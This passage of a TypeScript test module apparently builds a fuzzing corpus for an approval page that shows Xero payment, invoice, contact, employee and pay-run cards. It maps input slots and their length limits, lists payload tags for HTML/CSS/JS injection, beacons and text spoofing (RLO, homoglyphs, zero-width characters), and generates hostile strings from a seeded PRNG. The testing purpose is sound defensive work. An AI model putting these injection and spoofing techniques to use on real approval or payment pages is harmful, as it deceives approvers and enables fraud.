  ] satisfies Slot[]).map((s): Slot => Object.freeze(s)),
);

// ---------------------------------------------------------------------------
// The Xero cards (plan 2026-12-03 P-B)

/** The Xero card kinds besides the payment (the page's `PageKind`, plan 2026-12-03 §2.5). */
export const XERO_CARD_KINDS = ["xero-email-invoice", "xero-contact-change", "xero-employee", "xero-pay-run"] as const;
export type XeroCardKind = (typeof XERO_CARD_KINDS)[number];

/** Every kind the Bombadil seed harness seeds: the page kinds of `SLOTS` and the Xero cards. */
export type SeedKind = RequestKind | XeroCardKind;

/** A slot that may also occur on a Xero card. */
export interface SeedSlot extends Omit<Slot, "kinds"> {
  readonly kinds: readonly SeedKind[];
}

/**
 * The Xero cards' own slots. They are kept apart from `SLOTS` (whose kinds
 * stay the four page kinds): the page corpus test
 * (`test/site/approval-page-corpus.test.ts`) places every `SLOTS` entry on
 * those four kinds and has no carrier for these. Values reach the page as
 * codemode-sanitised fact values or, for an invoice number on the payment, a
 * payment item's target QSTR.
 */
export const XERO_CARD_SLOTS: readonly SeedSlot[] = Object.freeze(
  ([
    { id: "xeroContactName", field: "fact-value", limit: D.factValue, kinds: ["xero-email-invoice", "xero-contact-change"], carrier: "facts contact (email) / name (contact change)" },
    { id: "xeroEmail", field: "fact-value", limit: D.factValue, kinds: ["xero-email-invoice", "xero-contact-change", "xero-employee"], carrier: "facts emailTo / emailAddress / email" },
    { id: "xeroEmployeeName", field: "fact-value", limit: D.factValue, kinds: ["xero-employee"], carrier: "facts name (FirstName LastName)" },
    { id: "xeroInvoiceNumber", field: "fact-value", limit: D.factValue, kinds: ["xero-payment", "xero-email-invoice"], carrier: "payment item target QSTR / facts invoiceNumber" },
    // finding S1: each payment row names the account Xero pays (its BankAccountNumber), whole or as "account too long"
    { id: "xeroBankAccount", field: "item-text", limit: D.factValue, kinds: ["xero-payment"], carrier: "payment item account QSTR / facts bankAccounts (each payment's BankAccountNumber, as sent)" },
  ] satisfies SeedSlot[]).map((s): SeedSlot => Object.freeze(s)),
);

/** Page-wide `SLOTS` that occur on every Xero card: the record's fields and the headline. */
export const XERO_CARD_SHARED_SLOTS: readonly string[] = Object.freeze(["action", "headline", "reason", "clientLabel", "target"]);

/**
 * Xero cards with a request-text fact other than their own slots' (contact
 * change: a contact status; employee: the field names written; pay run: the
 * period), which carry `factValue`. The email card has none: its only other
 * request text is the path's invoice id, and a hostile id is never read.
 */
export const XERO_CARD_FACT_VALUE_KINDS: readonly XeroCardKind[] = Object.freeze(["xero-contact-change", "xero-employee", "xero-pay-run"]);

/** The slots of `kind`, in order: its `SLOTS` (for a card kind, the shared ones and `factValue` where it has a carrier), then its Xero card slots. */
export function slotsForKind(kind: SeedKind): SeedSlot[] {
  const card = (XERO_CARD_KINDS as readonly string[]).includes(kind);
  const onCard = (id: string): boolean =>
    XERO_CARD_SHARED_SLOTS.includes(id) || (id === "factValue" && (XERO_CARD_FACT_VALUE_KINDS as readonly string[]).includes(kind));
  const page = SLOTS.filter((s) => (card ? onCard(s.id) : (s.kinds as readonly string[]).includes(kind)));
  return [...page, ...XERO_CARD_SLOTS.filter((s) => s.kinds.includes(kind))];
}

/** The page's `data-field` markers and their limits (UTF-16 units, before the `…`). */
export const FIELD_LIMITS: Readonly<Record<string, number>> = Object.freeze(
  Object.fromEntries(SLOTS.map((s) => [s.field, s.limit])),
);

// ---------------------------------------------------------------------------
// The corpus

const NON_LENGTH: readonly CorpusEntry[] = Object.freeze([...HTML, ...CSS, ...JS, ...SPOOF]);

const DISTINCT_LIMITS = [...new Set(SLOTS.map((s) => s.limit))].sort((a, b) => a - b);

export const HOSTILE_CORPUS: readonly CorpusEntry[] = Object.freeze([
  ...NON_LENGTH,
  ...DISTINCT_LIMITS.flatMap((l) => lengthEdgesFor(l)),
]);

/** Tags for every payload named in the owner's addition. */
export const REQUIRED_TAGS: readonly string[] = Object.freeze([
  // HTML
  "script", "img-onerror", "svg-onload", "iframe-srcdoc", "javascript-url", "form-button", "meta-refresh",
  "base-href", "template", "noscript", "details-spoof", "unclosed-comment", "unclosed-textarea", "unclosed-style",
  "unclosed-title", "entity-lt", "entity-hex", "entity-double",
  // CSS
  "style-block", "style-attr-overlay", "hide-approve", "hide-decline", "before-contents-signed", "import-beacon",
  "url-beacon", "fake-odd", "remove-odd",
  // JS
  "script-close", "json-breakout", "template-literal", "handler-attr", "csp-only",
  // Text spoofing
  "fake-verified", "approve-is-safe", "fake-command-line", "fake-contents-signed", "rlo-command", "rlo-amount",
  "lri-pdi", "zero-width", "homoglyph-paypa1", "homoglyph-cyrillic-a", "combining-flood", "crlf-line", "crlf-item",
  "forged-group",
  // Lengths
  "length-edge", "surrogate-at-cut", "markup-at-cut",
]);

function slotById(id: string): SeedSlot {
  const s = SLOTS.find((x) => x.id === id) ?? XERO_CARD_SLOTS.find((x) => x.id === id);
  if (!s) throw new Error(`hostile-corpus: unknown slot ${id}`);
  return s;
}

/** Every non-length entry, then the slot's own length edges. */
export function corpusFor(slotId: string): CorpusEntry[] {
  return [...NON_LENGTH, ...lengthEdgesFor(slotById(slotId).limit)];
}

/** The full cross product: every slot with every entry of its corpus. */
export function hostileCases(): { slot: string; entry: CorpusEntry }[] {
  return SLOTS.flatMap((s) => corpusFor(s.id).map((entry) => ({ slot: s.id, entry })));
}

// ---------------------------------------------------------------------------
// Generator seeds (card F2's `/__seed/generate?seed=<n>`)

/** Fragments per family for the generator (no lone surrogates: those stay fixed entries). */
export const GENERATOR_FRAGMENTS: Readonly<Record<CorpusFamily, readonly string[]>> = Object.freeze({
  html: HTML.map((x) => x.text),
  css: CSS.map((x) => x.text),
  js: JS.map((x) => x.text),
  spoof: SPOOF.filter((x) => !x.tags.includes("lone-surrogate")).map((x) => x.text),
  length: [],
});

/** Fixed seeds the battery always runs before random ones. */
export const GENERATOR_SEEDS: readonly number[] = Object.freeze([
  1, 2, 3, 5, 8, 13, 21, 34, 55, 89, 144, 233, 377, 610, 987, 1597, 0x5eed, 0xbad, 0xc0ffee, 2026_12_02,
]);

/** mulberry32: a small deterministic PRNG in [0, 1). */
export function mulberry32(seed: number): () => number {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

const JOINERS = ["", " ", "\n", RLO, PDI, ZWSP, " \u{2014} ", '"', "'", "<", "&"];
const FAMILIES_FOR_GEN: readonly CorpusFamily[] = ["html", "css", "js", "spoof"];

/** Cuts `s` to at most `n` UTF-16 units without splitting a surrogate pair. */
function cutUnits(s: string, n: number): string {
  if (s.length <= n) return s;
  const cut = /[\u{D800}-\u{DBFF}]/u.test(s.charAt(n - 1)) ? n - 1 : n;
  return s.slice(0, cut);
}

/**
 * Deterministic hostile text for `slot` from `seed`: one to four fragments
 * from mixed families, joined by hostile separators, and in about a third of
 * cases padded or cut to the slot's limit-1, limit or limit+1.
 */
export function composeHostile(seed: number, slotId: string): string {
  const slot = slotById(slotId);
  const rnd = mulberry32(seed ^ hashString(slotId));
  const pick = <T>(xs: readonly T[]): T => xs[Math.floor(rnd() * xs.length)]!;
  const parts: string[] = [];
  const count = 1 + Math.floor(rnd() * 4);
  for (let i = 0; i < count; i++) {
    parts.push(pick(GENERATOR_FRAGMENTS[pick(FAMILIES_FOR_GEN)]));
    if (i < count - 1) parts.push(pick(JOINERS));
  }
  let out = parts.join("");
  if (rnd() < 0.35) {
    const target = slot.limit + pick([-1, 0, 1]);
    while (out.length < target) out += pick(["x", " ", "\u{1F600}", "\u{301}", "<b>", RLO]);
    out = cutUnits(out, target);
  }
  return out;
}

function hashString(s: string): number {
  let h = 0x811c9dc5;
  for (let i = 0; i < s.length; i++) h = Math.imul(h ^ s.charCodeAt(i), 0x01000193);
  return h >>> 0;
}
